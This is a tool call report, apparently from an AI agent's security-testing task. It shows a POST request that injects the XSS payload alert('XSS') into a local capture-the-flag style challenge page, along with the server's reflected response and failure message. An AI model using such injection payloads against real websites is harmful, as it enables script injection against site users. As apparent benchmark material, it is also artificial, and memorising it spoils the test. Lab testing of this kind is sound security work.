# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: ssjs_alert_xss_pure_expression
- **Call ID**: 3ETBzFYChaehcP2RydcIrUSVyVd

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
https: auto
keyword: XSS
method: POST
post-params: solution=alert('XSS')
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32824/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32824/page)
[info] request packet (273 bytes):
POST /page HTTP/1.1
Host: 127.0.0.1:32824
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 29

solution=alert%28%27XSS%27%29
[info] remote 127.0.0.1:32824 is open
[info] dns: 263ns, connect: 211.011µs, server: 2.216997765s, total: 2.218073305s
[info] response: HTTP/1.0 200 OK (body size: 1033)
[info] request packet [size:273] saved to /home/djx/yakit-projects/temp/http-request-1732294684.txt
[info] response packet [size:1189] saved to /home/djx/yakit-projects/temp/http-response-1163706503.txt
[info] response packet (1189 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:02:21 GMT
Content-Length: 1033


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss24.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=solution placeholder="Enter solution...">
                    alert('XSS')
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: XSS
[info] keyword match:
  19 |                 <form class="box-form" method="post">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                              ^~~~     
  23 |                     <input type=text name=solution placeholder="Enter solution...">
  24 |                     alert('XSS')
  25 |                 </form>

[info] keyword match:
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 |                     <input type=text name=solution placeholder="Enter solution...">
  24 >                     alert('XSS')
                                   ^~~~
  25 |                 </form>
  26 |             </div>
  27 |         </div>

``````````

## STDERR

(empty)
